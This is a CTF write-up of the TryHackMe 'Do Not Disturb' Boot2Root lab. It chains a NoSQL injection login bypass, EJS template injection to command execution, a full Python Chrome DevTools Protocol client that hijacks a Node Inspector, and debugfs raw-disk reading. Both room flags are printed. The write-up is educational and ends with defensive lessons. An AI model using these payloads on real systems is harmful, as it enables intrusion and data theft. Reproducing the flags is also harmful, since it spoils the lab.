Metadata
layout
default
title
TryHackMe Hacker Holidays 2026 Day 7: Do Not Disturb Writeup
description
A step-by-step TryHackMe Do Not Disturb Day 7 Boot2Root walkthrough covering NoSQL injection, EJS SSTI, Node.js Inspector exploitation, CDP and Linux disk-group privilege escalation.
permalink
/writeups/hacker-holidays-2026/day-07-do-not-disturb/
date
2026-12-26
author
Arpit Kumar
tags
TryHackMe
Hacker Holidays 2026
Do Not Disturb
Boot2Root
NoSQL Injection
EJS SSTI
Node.js Inspector
Linux Privilege Escalation
Digital Security
TryHackMe Hacker Holidays 2026 — Day 7: Do Not Disturb
Room: Do Not Disturb
Event: Hacker Holidays 2026 — Day 7
Category: Boot2Root
Difficulty: Medium
Points: 90
Platform: TryHackMe

Author: Arpit Kumar
Focus: NoSQL injection, EJS Server-Side Template Injection (SSTI), Node.js Chrome DevTools Protocol (CDP), and Linux privilege escalation through raw disk access.

Spoiler warning: This walkthrough contains the exploitation path and both room flags. Use it for learning and revision after attempting the room yourself.

1. Room overview
The objective of this Boot2Root challenge is to obtain the user flag and the root flag from the Byte Lotus poolside application. The exposed web application uses Node.js and Express. After gaining access to the staff console, the confirmation-template preview can be abused to execute operating-system commands. The foothold runs as poolside.

Local enumeration then reveals a separate Node.js process running as pipelinesvc, with the Node Inspector bound to localhost on port 9229. The Inspector can be reached from the compromised application host using the Chrome DevTools Protocol. The pipelinesvc account belongs to the Linux disk group, which grants access to the underlying block device. The final step uses debugfs to read the root flag from the filesystem.

Attack path at a glance
Enumerate the target and identify SSH and HTTP.
Bypass the login using a NoSQL injection payload.
Access the staff console and locate the EJS preview function.
Confirm SSTI, then demonstrate command execution as poolside.
Read the user flag and enumerate local services and processes.
Discover the Node.js Inspector on 127.0.0.1:9229.
Use a Python CDP helper to execute a command inside the pipelinesvc Node process.
Confirm pipelinesvc belongs to the disk group.
Use debugfs against /dev/nvme0n1p1 to read the root flag.
2. Lab setup and target information
I connected to the TryHackMe AttackBox and started the lab machine. The addresses shown by the room were:

System	Address
AttackBox	10.144.128.9
Target	10.144.130.103
Set variables in the AttackBox terminal. Use the IP assigned to your own room instance if it is different:

export TARGET=10.144.130.103
export LHOST=10.144.128.9
TARGET is used in the commands throughout this walkthrough. LHOST records the AttackBox address; it is not required for the HTTP and CDP steps used here.

3. Enumeration — Nmap scan
I started with a full TCP port scan, including default scripts and service-version detection:

nmap -Pn -sC -sV -p- -T4 -oN nmap.txt "$TARGET"
Observed result
The scan identified two open TCP ports:

Port	Service	Version / detail
22/tcp	SSH	OpenSSH 9.6p1 Ubuntu 3ubuntu13.18
80/tcp	HTTP	Node.js / Express middleware
The target was reachable, and all other scanned TCP ports were reported closed.

Initial assessment: HTTP on port 80 was the primary attack surface. SSH was noted for later investigation if credentials became available.

4. Web enumeration — homepage and directories
I checked the homepage and saved its response headers and HTML:

curl -i "http://$TARGET/"
The page was titled Byte Lotus — Poolside and displayed a staff / guest login form. The form submitted a POST request to /login with the fields username and password.

I then ran FFUF with a common directory wordlist:

ffuf -u "http://$TARGET/FUZZ" \
  -w /usr/share/wordlists/dirb/common.txt \
  -mc 200,301,302,403 \
  -t 40
Interesting results
Path	Status	Observation
/logout	302	Logout/session route
/staff	403	Staff page was protected before authentication
The /staff response indicated that the route existed but was not accessible without a valid session. The next step was to inspect the login behavior.

5. Initial access — NoSQL injection in the login form
The login endpoint accepted form parameters named username and password. I tested a NoSQL operator-shaped parameter for both fields:

curl -sS -i -c jar.txt \
  -X POST "http://$TARGET/login" \
  --data 'username[$ne]=x&password[$ne]=x'
Observed response
The server returned:

HTTP/1.1 302 Found
Location: /staff
Set-Cookie: connect.sid=...
The important evidence was the redirect to /staff and the new connect.sid session cookie. The cookie was saved to jar.txt for subsequent requests.

The $ne operator is commonly interpreted as “not equal” by document databases. In this challenge, submitting object-style parameters instead of ordinary strings caused the login check to accept the request.

I used the saved cookie to access the staff page:

curl -sS -i -b jar.txt "http://$TARGET/staff"
The response was 200 OK. The page displayed the Cabana Desk staff console and showed that the session was signed in as attendant.

What the staff page revealed
The staff console contained a confirmation-template form with:

<form method="post" action="/staff/preview">
  <textarea name="template">Dear <%= guest %>, your Byte Lotus cabana is confirmed.</textarea>
</form>
The page explicitly identified the template syntax as EJS and submitted the template field to /staff/preview. This became the next testing point.

6. Confirming EJS Server-Side Template Injection
Before attempting command execution, I used a harmless arithmetic expression to check whether the submitted template was evaluated by the server:

curl -sS -i -b jar.txt \
  -X POST "http://$TARGET/staff/preview" \
  --data-urlencode 'template=<%= 7*7 %>'
Observed result
The preview section rendered:

49
This confirmed that the user-controlled EJS template was evaluated server-side. The issue was therefore an EJS Server-Side Template Injection (SSTI).

7. EJS SSTI to operating-system command execution
After confirming template evaluation, I tested whether the template could access Node.js modules and execute a harmless identity command:

curl -sS -b jar.txt \
  -X POST "http://$TARGET/staff/preview" \
  --data-urlencode "template=<%= process.mainModule.require('child_process').execSync('id').toString() %>"
Observed result
The preview returned:

uid=996(poolside) gid=996(poolside) groups=996(poolside)
This confirmed operating-system command execution in the context of the web application user, poolside.

Foothold obtained: poolside (UID 996).

8. User flag and local enumeration
I used the SSTI command-execution primitive to inspect the account, home directory, user flag location, listening services, and running processes:

curl -sS -b jar.txt \
  -X POST "http://$TARGET/staff/preview" \
  --data-urlencode "template=<%= process.mainModule.require('child_process').execSync('whoami; id; pwd; ls -la /home/poolside; echo USER_FLAGS; find /home -maxdepth 3 -type f -name user.txt -print 2>/dev/null; echo LISTENERS; ss -lntp 2>/dev/null; echo PROCESSES; ps -ef').toString() %>"
Important findings
The output confirmed:

poolside
uid=996(poolside) gid=996(poolside) groups=996(poolside)
/opt/poolside
The user flag file was found at:

/home/poolside/user.txt
The same enumeration showed a local listener:

127.0.0.1:9229
The process list identified a second Node.js service:

pipelinesvc  607  1  /usr/bin/node --inspect=127.0.0.1:9229 processor.js
poolside     609  1  /usr/bin/node app.js
This was the key privilege-escalation clue. The processor.js service was running as pipelinesvc, and its Node Inspector was listening only on localhost.

Read the user flag
I retrieved the user flag directly through the EJS execution point:

curl -sS -b jar.txt \
  -X POST "http://$TARGET/staff/preview" \
  --data-urlencode "template=<%= process.mainModule.require('child_process').execSync('cat /home/poolside/user.txt').toString() %>"
User flag:

THM{w4rm_s3ss10n_h1j4ck3d}
This flag was read from /home/poolside/user.txt on the target machine.

9. Inspecting the Node.js Inspector
I queried the local Node Inspector discovery endpoint from the compromised host:

curl -s http://127.0.0.1:9229/json/list
The response exposed a webSocketDebuggerUrl similar to:

ws://127.0.0.1:9229/8a128ebc-a443-4842-b5aa-263e01e1c90c
The exact identifier is generated by the running instance and can differ. The response also identified the inspected process as:

file:///opt/pipelinesvc/telemetry/processor.js
I checked the Python version, block-device permissions, and debugfs availability through the web command-execution primitive:

curl -sS -b jar.txt \
  -X POST "http://$TARGET/staff/preview" \
  --data-urlencode "template=<%= process.mainModule.require('child_process').execSync('python3 --version; ls -l /dev/nvme0n1p1; ls -l /usr/sbin/debugfs').toString() %>"
Observed details
Python 3.12.3
brw-rw---- 1 root disk ... /dev/nvme0n1p1
-rwxr-xr-x ... /usr/sbin/debugfs
The block device was owned by root:disk, and the debugfs utility was installed. This suggested that obtaining execution as a member of the disk group could provide access to the underlying filesystem.

10. Node.js Inspector exploitation with Chrome DevTools Protocol
The Node Inspector supports the Chrome DevTools Protocol (CDP) over WebSocket. I created a small Python client on the AttackBox to connect to the local Inspector from the target and send a Runtime.evaluate request.

10.1 Create the Python CDP helper on the AttackBox
On the AttackBox, create /tmp/cdp.py:

cat > /tmp/cdp.py <<'PY'
import socket, base64, os, json, struct, sys
import urllib.request
from urllib.parse import urlparse

cmd = base64.b64decode(sys.argv[1]).decode()

targets = json.load(urllib.request.urlopen(
    "http://127.0.0.1:9229/json/list"
))
path = urlparse(targets[0]["webSocketDebuggerUrl"]).path

s = socket.create_connection(("127.0.0.1", 9229))

key = base64.b64encode(os.urandom(16)).decode()
request = (
    f"GET {path} HTTP/1.1\r\n"
    "Host: 127.0.0.1:9229\r\n"
    "Upgrade: websocket\r\n"
    "Connection: Upgrade\r\n"
    f"Sec-WebSocket-Key: {key}\r\n"
    "Sec-WebSocket-Version: 13\r\n\r\n"
)

s.sendall(request.encode())
response = b""
while b"\r\n\r\n" not in response:
    response += s.recv(1)

if b"101 Switching Protocols" not in response:
    raise RuntimeError(response.decode(errors="replace"))

def exact(n):
    data = b""
    while len(data) < n:
        part = s.recv(n - len(data))
        if not part:
            raise ConnectionError("WebSocket closed")
        data += part
    return data

def send(obj):
    data = json.dumps(obj).encode()
    mask = os.urandom(4)
    length = len(data)
    header = bytearray([0x81])

    if length < 126:
        header.append(0x80 | length)
    elif length < 65536:
        header.append(0x80 | 126)
        header += struct.pack(">H", length)
    else:
        header.append(0x80 | 127)
        header += struct.pack(">Q", length)

    header += mask
    s.sendall(bytes(header) + bytes(
        b ^ mask[i % 4] for i, b in enumerate(data)
    ))

def receive():
    first = exact(2)
    opcode = first[0] & 0x0F
    length = first[1] & 0x7F

    if length == 126:
        length = struct.unpack(">H", exact(2))[0]
    elif length == 127:
        length = struct.unpack(">Q", exact(8))[0]

    mask = exact(4) if first[1] & 0x80 else None
    data = exact(length)

    if mask:
        data = bytes(b ^ mask[i % 4] for i, b in enumerate(data))

    return opcode, data

expression = (
    "(()=>{const cp=process.mainModule.require('child_process');"
    "try{return cp.execSync(" + json.dumps(cmd) +
    ",{encoding:'utf8'}); }"
    "catch(e){return String(e.stdout||'')+String(e.stderr||'')"
    "+String(e.message||e);}})()"
)

send({
    "id": 1,
    "method": "Runtime.evaluate",
    "params": {
        "expression": expression,
        "returnByValue": True
    }
})

while True:
    opcode, data = receive()

    if opcode == 8:
        break
    if opcode != 1:
        continue

    msg = json.loads(data)

    if msg.get("id") == 1:
        result = msg.get("result", {}).get("result", {})
        print(result.get("value", json.dumps(msg)))
        break

s.close()
PY
10.2 Encode the helper for transfer
The SSTI command-execution point runs on the target, while the helper file was created on the AttackBox. I encoded the helper as Base64 so it could be transferred through the existing command-execution channel:

CDP_B64=$(base64 -w0 /tmp/cdp.py)
Then I sent the encoded script to the target, decoded it into /tmp/cdp.py, and used it to run id through the Inspector:

curl -sS -b jar.txt \
  -X POST "http://$TARGET/staff/preview" \
  --data-urlencode "template=<%= process.mainModule.require('child_process').execSync('echo ${CDP_B64} | base64 -d > /tmp/cdp.py && python3 /tmp/cdp.py aWQ=').toString() %>"
aWQ= is the Base64 representation of id.

10.3 Verify execution as pipelinesvc
The Inspector evaluated the command in the context of the processor.js Node process. The response was:

uid=995(pipelinesvc) gid=995(pipelinesvc) groups=995(pipelinesvc),6(disk)
This confirmed that the CDP connection was executing commands as pipelinesvc, and that this account belonged to the disk group.

11. Privilege escalation — disk group and debugfs
The disk group can grant direct access to block devices. In this room, /dev/nvme0n1p1 was owned by root:disk and had group read/write permissions. Because pipelinesvc belonged to disk, the process could use debugfs to inspect the filesystem on that device.

I Base64-encoded the debugfs command on the AttackBox:

ROOTCMD_B64=$(printf '%s' 'debugfs -R "cat /root/root.txt" /dev/nvme0n1p1 2>/dev/null' | base64 -w0)
Then I passed the encoded command to the CDP helper through the EJS execution point:

curl -sS -b jar.txt \
  -X POST "http://$TARGET/staff/preview" \
  --data-urlencode "template=<%= process.mainModule.require('child_process').execSync('python3 /tmp/cdp.py ${ROOTCMD_B64}').toString() %>"
The CDP helper caused the Node process running as pipelinesvc to execute:

debugfs -R "cat /root/root.txt" /dev/nvme0n1p1
Observed result
The command returned the contents of /root/root.txt:

THM{r4w_d1sk_4cc3ss_w4s_t00_much}
Root flag: THM{r4w_d1sk_4cc3ss_w4s_t00_much}

The root flag was read from the filesystem using the disk group access, rather than by obtaining a conventional interactive root shell.

12. Flags
Both flags were retrieved directly from the target machine during this session.

Objective	Flag	Evidence
User	THM{w4rm_s3ss10n_h1j4ck3d}	Read /home/poolside/user.txt
Root	THM{r4w_d1sk_4cc3ss_w4s_t00_much}	Read /root/root.txt through debugfs on /dev/nvme0n1p1
13. Key takeaways and defensive lessons
NoSQL injection
Validate the type and shape of every authentication input on the server.
Do not pass untrusted request objects directly into database query filters.
Use parameterized, allow-listed query construction and explicit string validation.
Add negative tests for operator-shaped values such as $ne.
EJS SSTI
Do not compile or render user-supplied strings as executable EJS templates.
Treat templates as trusted application code, not user content.
Prefer fixed templates with escaped data variables.
Run the web application with the minimum permissions required.
Node.js Inspector exposure
Do not enable the Node Inspector in production unless there is a tightly controlled operational need.
Never expose the Inspector to untrusted users or application processes.
A loopback-only binding is not sufficient protection when another compromised local process can connect to it.
Disable debugging endpoints in production and isolate services with separate users, namespaces, and network controls.
Linux disk group and raw block-device access
Membership in the disk group is highly privileged and should be treated similarly to root-level access.
Avoid granting service accounts access to raw block devices.
Review device-node permissions and group memberships regularly.
Use least-privilege service accounts and mandatory access controls where appropriate.
14. Conclusion
The Do Not Disturb room demonstrated how several weaknesses can combine into a complete compromise. A NoSQL injection bypassed the login, an EJS SSTI provided command execution as poolside, and a locally exposed Node.js Inspector enabled command execution in the pipelinesvc process. The disk group membership then allowed access to the underlying filesystem through debugfs, exposing the root flag.

The most important lesson is that local-only debugging interfaces and powerful Linux groups can become critical privilege-escalation paths after an initial web compromise. Applications should avoid evaluating user-controlled templates, disable production debugging interfaces, and keep service accounts away from raw disk access.

Further reading
TryHackMe
Node.js Debugger / Inspector documentation
EJS documentation
GNU debugfs manual
